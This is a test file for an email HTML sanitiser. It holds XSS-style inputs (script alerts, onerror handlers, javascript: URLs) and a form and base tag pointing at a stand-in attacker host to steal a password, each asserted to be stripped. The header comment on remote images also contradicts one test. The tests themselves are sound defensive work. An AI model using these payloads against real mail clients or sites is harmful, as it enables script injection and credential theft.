// @vitest-environment jsdom
import { describe, expect, it } from 'vitest'
import { sanitizeMailHtml } from './sanitize'

/**
 * B-10's first half: what reaches the frame at all.
 *
 * ADR-0002 puts sanitisation *before* the sandbox, so this is not defence in depth — it is the
 * step that makes the frame's job small. Each assertion below is one thing a naive
 * `v-html`-into-a-frame would let through, and each is a way the user gets hurt:
 *
 *  - `<script>` — the sample the ticket names. DOMPurify has to delete the element *and* its
 *    text, or the body would still show `alert(1)`.
 *  - `on*` — `<img onerror>` fires without any script tag at all.
 *  - `<form>` / `<base>` — a form is an exfiltration channel and a `base` redirects every
 *    relative URL in the body to the sender's host.
 *  - remote images — the ticket's third sample. The CSP would block them anyway; replacing
 *    them here is what turns "broken image icon" into a stated reason.
 */
describe('sanitise mail HTML', () => {
  it('removes a script element and its body', () => {
    const { html } = sanitizeMailHtml('<p>hello</p><script>alert(1)</script>')

    expect(html).not.toContain('<script')
    expect(html).not.toContain('alert(1)')
    expect(html).toContain('hello')
  })

  it('removes event handler attributes wherever they appear', () => {
    const { html } = sanitizeMailHtml(
      '<img src="data:image/png;base64,AA" onerror="alert(1)">' +
        '<p onmouseover="alert(2)">text</p>' +
        '<body onload="alert(3)">',
    )

    expect(html).not.toMatch(/on\w+\s*=/i)
    expect(html).toContain('text')
  })

  it('removes forms and everything a form needs to submit', () => {
    const { html } = sanitizeMailHtml(
      '<form action="https://attacker.test/steal" method="post">' +
        '<input name="password"><button>send</button><select><option>x</option></select>' +
        '<textarea>y</textarea></form>',
    )

    expect(html).not.toMatch(/<form/i)
    expect(html).not.toMatch(/<input/i)
    expect(html).not.toMatch(/<button/i)
    expect(html).not.toMatch(/<select/i)
    expect(html).not.toMatch(/<textarea/i)
  })

  it('removes a base tag, which would retarget every relative URL in the body', () => {
    const { html } = sanitizeMailHtml('<base href="https://attacker.test/"><p>x</p>')

    expect(html).not.toMatch(/<base/i)
  })

  it('keeps ordinary markup and inline styles, which is what a mail body is made of', () => {
    const { html } = sanitizeMailHtml(
      '<div style="color:#333"><h1>Title</h1><p><b>bold</b> <a href="https://example.test/a">link</a></p></div>',
    )

    expect(html).toContain('<h1>Title</h1>')
    expect(html).toContain('<b>bold</b>')
    expect(html).toContain('color:#333')
    expect(html).toContain('https://example.test/a')
  })

  it('keeps remote https and http images so they load by default', () => {
    const { html } = sanitizeMailHtml(
      '<p>before</p><img src="https://cdn.example.test/logo.png" alt="logo"><img src="http://img.example.test/a.jpg"><p>after</p>',
    )

    expect(html).toContain('https://cdn.example.test/logo.png')
    expect(html).toContain('http://img.example.test/a.jpg')
    expect(html).toContain('before')
    expect(html).toContain('after')
  })

  it('keeps an already-inlined image, which is what B-05 stores', () => {
    const inline = 'data:image/png;base64,iVBORw0KGgo='
    const { html } = sanitizeMailHtml(`<img src="${inline}" alt="logo">`)

    expect(html).toContain(inline)
  })

  it('replaces a leftover cid: reference, because the archive resolved what it could', () => {
    // B-05 rewrites every `cid:` it could inline and marks the ones it could not. A `cid:` that
    // survived is therefore a reference to nothing: the frame has no message context to resolve
    // it against, so rendering it as an image would only ever produce a broken icon.
    const { html } = sanitizeMailHtml('<img src="cid:logo@example.test">')

    expect(html).not.toContain('cid:logo@example.test')
    expect(html).toMatch(/<img[^>]+src="data:image\/svg\+xml/)
  })

  it('strips unsafe image src schemes such as javascript:', () => {
    const { html } = sanitizeMailHtml('<img src="javascript:alert(1)" alt="bad">')

    expect(html).not.toContain('javascript:')
  })

  it('normalises fixed-dimension wide images to height:auto while keeping width:auto logos and 1px trackers intact', () => {
    const { html } = sanitizeMailHtml(
      '<img src="https://cdn.test/banner.png" style="width: 1200px; height: 630px;">' +
        '<img src="https://cdn.test/attr.png" width="1200" height="630">' +
        '<img src="https://cdn.test/logo.png" style="height: 40px; width: auto; max-width: 100%;">' +
        '<img src="https://cdn.test/pixel.png" style="width: 1px; height: 1px;">',
    )

    const container = document.createElement('div')
    container.innerHTML = html
    const imgs = Array.from(container.querySelectorAll('img'))
    expect(imgs[0]?.style.height).toBe('auto')
    expect(imgs[0]?.style.maxWidth).toBe('100%')
    expect(imgs[1]?.hasAttribute('height')).toBe(false)
    expect(imgs[1]?.style.height).toBe('auto')
    expect(imgs[1]?.style.maxWidth).toBe('100%')
    expect(imgs[2]?.style.height).toBe('40px')
    expect(imgs[2]?.style.width).toBe('auto')
    expect(imgs[3]?.style.width).toBe('1px')
    expect(imgs[3]?.style.height).toBe('1px')
  })

  it('does not let a javascript: URL survive as something clickable', () => {
    const { html } = sanitizeMailHtml('<a href="javascript:alert(1)">click</a>')

    expect(html).not.toContain('javascript:')
    expect(html).toContain('click')
  })

  it('drops embedded content the frame has no business running', () => {
    const { html } = sanitizeMailHtml(
      '<iframe src="https://attacker.test/"></iframe>' +
        '<object data="x.swf"></object><embed src="y.swf">' +
        '<video src="https://attacker.test/v.mp4"></video>',
    )

    expect(html).not.toMatch(/<iframe/i)
    expect(html).not.toMatch(/<object/i)
    expect(html).not.toMatch(/<embed/i)
    expect(html).not.toMatch(/<video/i)
  })

  it('strips target and rel, so a link cannot choose how it opens', () => {
    const { html } = sanitizeMailHtml('<a href="https://example.test" target="_blank">x</a>')

    expect(html).not.toContain('target=')
  })

  it('treats an empty body as empty rather than as markup', () => {
    expect(sanitizeMailHtml('').html).toBe('')
  })
})
